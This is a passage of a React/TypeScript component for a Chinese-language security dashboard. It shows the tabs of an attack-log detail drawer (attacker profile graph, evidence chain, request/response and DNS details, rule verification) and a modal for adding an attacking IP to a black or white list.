                        {
                            key: 'attackerPortrait',
                            label: '攻击者画像',
                            children: (() => {
                                const { attackNodes, attackEdges } = getAttackPortraitData();
                                return (
                                    <>
                                        <div style={{ borderRadius: '6px' }}>
                                            <style dangerouslySetInnerHTML={{ __html: attackPortraitStyles }} />
                                            <div style={{
                                                width: '100%',
                                                height: portraitExpandedSubNodes.size > 0 ? '900px' : (portraitExpandedNodes.size > 0 ? '750px' : '550px'),
                                                transition: 'height 0.3s ease'
                                            }} className="attack-portrait-flow">
                                                <ReactFlow
                                                    nodes={attackNodes}
                                                    edges={attackEdges}
                                                    nodeTypes={nodeTypes}
                                                    onNodeClick={(_event, node) => {
                                                        if (['target', 'method', 'industry', 'port'].includes(node.id)) {
                                                            handlePortraitNodeClick(node.id);
                                                        } else if (node.id.startsWith('method-') && !node.id.includes('-1-')) {
                                                            handlePortraitSubNodeClick(node.id);
                                                        }
                                                    }}
                                                    fitView
                                                    fitViewOptions={{ padding: 0.2 }}
                                                    zoomOnScroll={false}
                                                    nodesDraggable={false}
                                                    nodesConnectable={false}
                                                >
                                                    <Controls showZoom={true} showFitView={true} showInteractive={false} />
                                                    <Background />
                                                </ReactFlow>
                                            </div>
                                        </div>
                                    </>
                                );
                            })(),
                        },
                        {
                            key: 'evidenceChain',
                            label: '攻击证据链',
                            children: (() => {
                                const { nodes, edges } = getFlowData();
                                return (
                                    <div style={{ height: '400px', width: '100%', position: 'relative' }} className="attack-portrait-flow">
                                        <ReactFlow
                                            nodes={nodes}
                                            edges={edges}
                                            nodeTypes={nodeTypes}
                                            fitView
                                            minZoom={0.5}
                                            maxZoom={1.5}
                                            defaultEdgeOptions={{
                                                type: 'smoothstep',
                                                animated: true,
                                                style: {
                                                    stroke: '#b1b1b7',
                                                    strokeWidth: 1,
                                                    strokeDasharray: '5 5',
                                                },
                                                markerEnd: { type: MarkerType.ArrowClosed, color: '#b1b1b7' },
                                            }}
                                            proOptions={{ hideAttribution: true }}
                                        >
                                            <Background />
                                            <Controls showInteractive={false} />
                                        </ReactFlow>
                                        <style>
                                            {`
                                            .react-flow__attribution {
                                                display: none !important;
                                            }
                                        `}
                                        </style>
                                    </div>
                                );
                            })(),
                        },
                        {
                            key: 'logDetail',
                            label: '日志详情',
                            children: <Empty description="暂无数据" />,
                        },
                        {
                            key: 'logInfo',
                            label: '日志信息',
                            children: (
                                <Space direction="vertical" style={{ width: '100%' }} size="large">
                                    <Card title="请求地址">
                                        <div style={{ display: 'flex', alignItems: 'center', gap: '8px', justifyContent: 'space-between', padding: '0 20px' }}>
                                            <div style={{ display: 'flex', alignItems: 'center', gap: '8px' }}>
                                                <Tag
                                                    color={getProtocolColor(selectedLog?.requestInfo?.protocol || '')}
                                                    bordered={false}
                                                >
                                                    {(selectedLog?.requestInfo?.protocol || 'unknown').toUpperCase()}
                                                </Tag>
                                                {!['dns', 'tcp', 'udp'].includes(selectedLog?.requestInfo?.protocol || '') && (
                                                    <Tag color="green" bordered={false}>
                                                        {selectedLog?.requestInfo?.method || 'GET'}
                                                    </Tag>
                                                )}
                                                <Typography.Text copyable>
                                                    {selectedLog?.requestInfo?.url || selectedLog?.requestInfo?.dnsName || selectedLog?.targetIp || ''}
                                                </Typography.Text>
                                                {!['dns', 'tcp', 'udp'].includes(selectedLog?.requestInfo?.protocol || '') && selectedLog?.responseInfo?.statusCode && (
                                                    <Tag color="gold" bordered={false}>
                                                        {selectedLog.responseInfo.statusCode}
                                                    </Tag>
                                                )}
                                            </div>
                                            {/* 下载PCAP包按钮 - 根据权限控制 */}
                                            {selectedPermissions.includes('pacp_retention') && (
                                                <Button type="link">下载PCAP包</Button>
                                            )}
                                        </div>
                                    </Card>

                                    {(selectedLog?.dnsResponse || selectedLog?.requestInfo?.protocol === 'dns') && (
                                        <Card title="DNS响应">
                                            <div style={{ padding: '0 20px' }}>
                                                <Tabs
                                                    items={[
                                                        {
                                                            key: 'header',
                                                            label: '报文头',
                                                            children: (
                                                                <Descriptions bordered column={2} size="small">
                                                                    <Descriptions.Item label="报文标识">
                                                                        {selectedLog?.dnsResponse?.header.id}
                                                                    </Descriptions.Item>
                                                                    <Descriptions.Item label="响应标志">
                                                                        {selectedLog?.dnsResponse?.header.qr ? '响应' : '查询'}
                                                                    </Descriptions.Item>
                                                                    <Descriptions.Item label="操作码">
                                                                        {selectedLog?.dnsResponse?.header.opcode}
                                                                    </Descriptions.Item>
                                                                    <Descriptions.Item label="权威应答">
                                                                        {selectedLog?.dnsResponse?.header.aa ? '是' : '否'}
                                                                    </Descriptions.Item>
                                                                    <Descriptions.Item label="截断标志">
                                                                        {selectedLog?.dnsResponse?.header.tc ? '是' : '否'}
                                                                    </Descriptions.Item>
                                                                    <Descriptions.Item label="期望递归">
                                                                        {selectedLog?.dnsResponse?.header.rd ? '是' : '否'}
                                                                    </Descriptions.Item>
                                                                    <Descriptions.Item label="递归可用">
                                                                        {selectedLog?.dnsResponse?.header.ra ? '是' : '否'}
                                                                    </Descriptions.Item>
                                                                    <Descriptions.Item label="返回码">
                                                                        {selectedLog?.dnsResponse?.header.rcode}
                                                                    </Descriptions.Item>
                                                                    <Descriptions.Item label="问题数">
                                                                        {selectedLog?.dnsResponse?.header.qdcount}
                                                                    </Descriptions.Item>
                                                                    <Descriptions.Item label="回答数">
                                                                        {selectedLog?.dnsResponse?.header.ancount}
                                                                    </Descriptions.Item>
                                                                    <Descriptions.Item label="授权数">
                                                                        {selectedLog?.dnsResponse?.header.nscount}
                                                                    </Descriptions.Item>
                                                                    <Descriptions.Item label="附加数">
                                                                        {selectedLog?.dnsResponse?.header.arcount}
                                                                    </Descriptions.Item>
                                                                </Descriptions>
                                                            ),
                                                        },
                                                        {
                                                            key: 'answers',
                                                            label: '应答记录',
                                                            children: (
                                                                <Table
                                                                    dataSource={selectedLog?.dnsResponse?.answers.map((item: { name: string; type: string; ttl: number; data: string }, index: number) => ({ ...item, key: index }))}
                                                                    columns={[
                                                                        { title: '域名', dataIndex: 'name', key: 'name' },
                                                                        { title: '记录类型', dataIndex: 'type', key: 'type' },
                                                                        { title: 'TTL', dataIndex: 'ttl', key: 'ttl' },
                                                                        { title: '记录值', dataIndex: 'data', key: 'data' },
                                                                    ]}
                                                                    pagination={false}
                                                                    size="small"
                                                                />
                                                            ),
                                                        },
                                                        {
                                                            key: 'authority',
                                                            label: '权威记录',
                                                            children: (
                                                                <Table
                                                                    dataSource={selectedLog?.dnsResponse?.authority.map((item: { name: string; type: string; ttl: number; data: string }, index: number) => ({ ...item, key: index }))}
                                                                    columns={[
                                                                        { title: '域名', dataIndex: 'name', key: 'name' },
                                                                        { title: '记录类型', dataIndex: 'type', key: 'type' },
                                                                        { title: 'TTL', dataIndex: 'ttl', key: 'ttl' },
                                                                        { title: '记录值', dataIndex: 'data', key: 'data' },
                                                                    ]}
                                                                    pagination={false}
                                                                    size="small"
                                                                />
                                                            ),
                                                        },
                                                        {
                                                            key: 'additional',
                                                            label: '附加记录',
                                                            children: (
                                                                <Table
                                                                    dataSource={selectedLog?.dnsResponse?.additional.map((item: { name: string; type: string; ttl: number; data: string }, index: number) => ({ ...item, key: index }))}
                                                                    columns={[
                                                                        { title: '域名', dataIndex: 'name', key: 'name' },
                                                                        { title: '记录类型', dataIndex: 'type', key: 'type' },
                                                                        { title: 'TTL', dataIndex: 'ttl', key: 'ttl' },
                                                                        { title: '记录值', dataIndex: 'data', key: 'data' },
                                                                    ]}
                                                                    pagination={false}
                                                                    size="small"
                                                                />
                                                            ),
                                                        },
                                                    ]}
                                                />
                                            </div>
                                        </Card>
                                    )}

                                    {selectedLog?.requestInfo && (
                                        <Card title="请求信息">
                                            <div style={{ padding: '0 20px' }}>
                                                <Tabs
                                                    items={[
                                                        {
                                                            key: 'headers',
                                                            label: '请求头',
                                                            children: (
                                                                <Table
                                                                    columns={[
                                                                        { title: '名称', dataIndex: 'name', key: 'name' },
                                                                        { title: '值', dataIndex: 'value', key: 'value' },
                                                                    ]}
                                                                    dataSource={Object.entries(selectedLog.requestInfo.headers).map(([key, value], index: number) => ({
                                                                        key: index,
                                                                        name: key,
                                                                        value: value
                                                                    }))}
                                                                    pagination={false}
                                                                    size="small"
                                                                />
                                                            ),
                                                        },
                                                        {
                                                            key: 'body',
                                                            label: '请求体',
                                                            children: (
                                                                <pre style={{ whiteSpace: 'pre-wrap', wordWrap: 'break-word' }}>
                                                                    {selectedLog.requestInfo.body ? JSON.stringify(selectedLog.requestInfo.body, null, 2) : ''}
                                                                </pre>
                                                            ),
                                                        },
                                                        {
                                                            key: 'params',
                                                            label: '请求参数',
                                                            children: <Empty description="暂无数据" />,
                                                        },
                                                    ]}
                                                />
                                            </div>
                                        </Card>
                                    )}

                                    {selectedLog?.responseInfo && (
                                        <Card title="响应信息">
                                            <div style={{ padding: '0 20px' }}>
                                                <Tabs
                                                    items={[
                                                        {
                                                            key: 'headers',
                                                            label: '响应头',
                                                            children: (
                                                                <Table
                                                                    columns={[
                                                                        { title: '名称', dataIndex: 'name', key: 'name' },
                                                                        { title: '值', dataIndex: 'value', key: 'value' },
                                                                    ]}
                                                                    dataSource={Object.entries(selectedLog.responseInfo.headers).map(([key, value], index: number) => ({
                                                                        key: index,
                                                                        name: key,
                                                                        value: value
                                                                    }))}
                                                                    pagination={false}
                                                                    size="small"
                                                                />
                                                            ),
                                                        },
                                                        {
                                                            key: 'body',
                                                            label: '响应体',
                                                            children: (
                                                                <pre style={{ whiteSpace: 'pre-wrap', wordWrap: 'break-word' }}>
                                                                    {selectedLog.responseInfo.body ? JSON.stringify(selectedLog.responseInfo.body, null, 2) : ''}
                                                                </pre>
                                                            ),
                                                        },
                                                    ]}
                                                />
                                            </div>
                                        </Card>
                                    )}

                                    {selectedLog?.localVerification && (
                                        <Card title="二次本地校准">
                                            <div style={{ padding: '0 20px' }}>
                                                <Descriptions column={2}>
                                                    <Descriptions.Item label="规则名称">{selectedLog.localVerification.ruleName}</Descriptions.Item>
                                                    <Descriptions.Item label="规则号">{selectedLog.localVerification.protocolNumber}</Descriptions.Item>
                                                    <Descriptions.Item label="协议类型">{selectedLog.localVerification.protocolType}</Descriptions.Item>
                                                    <Descriptions.Item label="攻击类型">{selectedLog.localVerification.attackType}</Descriptions.Item>
                                                    <Descriptions.Item label="攻击特征">{selectedLog.localVerification.attackFeatures}</Descriptions.Item>
                                                </Descriptions>
                                            </div>
                                        </Card>
                                    )}
                                </Space>
                            ),
                        },
                        {
                            key: 'attackTrace',
                            label: '攻击溯源',
                            children: <Empty description="暂无数据" />,
                        },
                    ]}
                />
            </Drawer>

            <Modal
                title={`添加到${listType === 'black' ? '黑' : '白'}名单`}
                open={timeModalVisible}
                onOk={handleConfirmAddToList}
                onCancel={() => setTimeModalVisible(false)}
                okText="确认"
                cancelText="取消"
                centered
                style={{ top: '20px' }}
            >
                <Space direction="vertical" style={{ width: '100%' }} size="large">
                    <div>
                        <Typography.Text>IP地址：{selectedLog?.attackIp}</Typography.Text>
                    </div>
                    <Space direction="vertical" size="middle" style={{ width: '100%' }}>
                        <div style={{ display: 'flex', alignItems: 'center', gap: '8px' }}>
                            <InputNumber
                                min={0}
                                value={duration}
                                onChange={(value) => setDuration(value || 0)}
                                style={{ flex: 1 }}
                                disabled={timeUnit === 'forever'}
                            />
                            <Radio.Group
                                value={timeUnit}
                                onChange={(e) => handleTimeUnitChange(e.target.value)}
                                optionType="button"
                                buttonStyle="solid"
                                options={timeUnits.map(unit => ({
                                    label: unit.label,
                                    value: unit.value
                                }))}
                            />
                        </div>
                    </Space>
                </Space>
            </Modal>
        </div>
    );
};

export default AttackLogs;
